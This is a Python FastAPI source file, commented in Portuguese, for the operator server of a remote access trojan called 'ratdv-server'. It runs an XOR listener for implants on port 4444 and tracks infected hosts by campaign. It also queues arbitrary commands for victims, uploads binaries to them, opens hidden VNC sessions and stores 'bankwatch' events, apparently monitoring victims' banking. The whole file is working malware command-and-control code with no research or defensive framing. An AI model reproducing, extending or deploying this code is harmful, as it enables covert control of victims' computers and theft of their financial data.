"""ratdv-server — FastAPI: REST do operador + listener XOR do implant.

Rotas (fase B2):
  GET  /api/hosts              — implants registrados
  GET  /api/sessions           — sessões vivas
  GET  /api/events?host_id=    — eventos do bankwatch
  POST /api/tasks {host_id, command} — enfileira comando p/ o implant
  GET  /api/tasks?host_id=     — histórico de tarefas/resultados
  GET  /api/ws                 — WebSocket da UI (eventos em tempo real)

Listener XOR do implant: porta 4444 (start_listener, em background).
"""

import asyncio
import json
from contextlib import asynccontextmanager

from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse
from fastapi.middleware.cors import CORSMiddleware

from . import db, state
from .listener import start_listener
from .vnc import register_vnc_routes


@asynccontextmanager
async def lifespan(app: FastAPI):
    db.init()
    task = asyncio.create_task(start_listener(4444))
    yield
    task.cancel()


app = FastAPI(title="ratdv-server", lifespan=lifespan)
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_methods=["*"],
    allow_headers=["*", "X-Admin-Token"],
)

# --- auth simples do painel: X-Admin-Token ---
import os as _os

def _admin_token() -> str:
    conf = _os.path.join(_os.path.dirname(__file__), "..", "conf",
                         "admin_token.json")
    try:
        with open(conf, encoding="utf-8") as f:
            return json.load(f)["token"]
    except Exception:
        return _os.environ.get("ADMIN_TOKEN", "ratdv-admin-default")

@app.middleware("http")
async def admin_auth(request, call_next):
    path = request.url.path
    if request.method == "OPTIONS":
        return await call_next(request)   # preflight CORS: sem auth
    if path.startswith("/api/") and path != "/api/health":
        tok = request.headers.get("X-Admin-Token", "")
        if tok != _admin_token():
            return JSONResponse({"error": "unauthorized"}, status_code=401)
    return await call_next(request)

register_vnc_routes(app)


@app.get("/api/hosts")
def list_hosts():
    rows = db.q("SELECT id, campaign, hw, host, user, first_seen, last_seen "
                "FROM hosts ORDER BY last_seen DESC")
    return [dict(r) for r in rows]


@app.get("/api/sessions")
def list_sessions():
    rows = db.q("SELECT s.id, s.host_id, s.peer, s.connected_at, "
                "s.disconnected_at, h.host, h.user, h.campaign "
                "FROM sessions s JOIN hosts h ON h.id = s.host_id "
                "ORDER BY s.id DESC LIMIT 100")
    return [dict(r) for r in rows]


@app.get("/api/events")
def list_events(host_id: int | None = None, limit: int = 100):
    if host_id:
        rows = db.q("SELECT * FROM events WHERE host_id=? "
                    "ORDER BY id DESC LIMIT ?", (host_id, limit))
    else:
        rows = db.q("SELECT * FROM events ORDER BY id DESC LIMIT ?", (limit,))
    return [dict(r) for r in rows]


@app.post("/api/tasks")
async def create_task(body: dict):
    host_id = int(body.get("host_id", 0))
    command = body.get("command", "")
    if not host_id or not command:
        return JSONResponse(status_code=400,
                            content={"error": "host_id e command obrigatórios"})
    task_id = db.ex("INSERT INTO tasks (host_id, command) VALUES (?,?)",
                    (host_id, command))
    state.get_queue(host_id).put_nowait(command)
    return {"task_id": task_id}


@app.post("/api/fsput/{host_id}")
async def fsput(host_id: int, request: Request):
    """Upload binário para o implant: body cru = blob; query: name.
    O server enfileira como quadro FS_PUT binário (o formato que o
    dispatcher espera) — sem passar por JSON (o texto corrompia)."""
    from fastapi import Query
    name = request.query_params.get("name", "file.bin")
    blob = await request.body()
    if not blob:
        return JSONResponse(status_code=400, content={"error": "body vazio"})
    header = f"FS_PUT\n{name}\n{len(blob)}\n".encode()
    frame = header + blob
    state.get_queue(host_id).put_nowait(frame)
    return {"ok": True, "name": name, "bytes": len(blob)}


@app.get("/api/tasks")
def list_tasks(host_id: int | None = None, limit: int = 100):
    if host_id:
        rows = db.q("SELECT * FROM tasks WHERE host_id=? "
                    "ORDER BY id DESC LIMIT ?", (host_id, limit))
    else:
        rows = db.q("SELECT * FROM tasks ORDER BY id DESC LIMIT ?", (limit,))
    return [dict(r) for r in rows]


@app.get("/api/ws")
async def ws_endpoint(websocket):
    """WebSocket da UI: recebe ping de eventos (fase B3 usa de verdade)."""
    await websocket.accept()
    try:
        while True:
            if state.ui_event.is_set():
                state.ui_event.clear()
                await websocket.send_json({"event": "update"})
            await asyncio.sleep(1)
    except Exception:
        pass


@app.get("/api/health")
def health():
    return {"status": "ok"}


@app.post("/api/vnc-request/{host_id}")
def vnc_request(host_id: int, body: dict = None):
    from . import vnc as vncmod
    hidden = bool((body or {}).get("hidden", False))
    ok = vncmod.vnc_request(host_id, hidden=hidden)
    return {"ok": ok, "hidden": hidden}


@app.get("/api/campaigns")
def list_campaigns():
    from .listener import CAMPAIGNS
    return CAMPAIGNS


@app.post("/api/campaigns")
def add_campaign(body: dict):
    """{campaign, token} — salva no conf e recarrega (sem ssh na VPS)."""
    import os
    from .listener import load_campaigns, CAMPAIGNS
    campaign = body.get("campaign", "").strip()
    token = body.get("token", "").strip()
    if not campaign or not token:
        return JSONResponse(status_code=400,
                            content={"error": "campaign e token obrigatórios"})
    path = os.environ.get("RATDV_CONF", "/app/conf/campaigns.json")
    try:
        with open(path, encoding="utf-8") as f:
            data = json.load(f)
    except (FileNotFoundError, json.JSONDecodeError):
        data = {}
    data[campaign] = token
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)
    load_campaigns(path)
    return {"ok": True, "campaigns": list(CAMPAIGNS)}
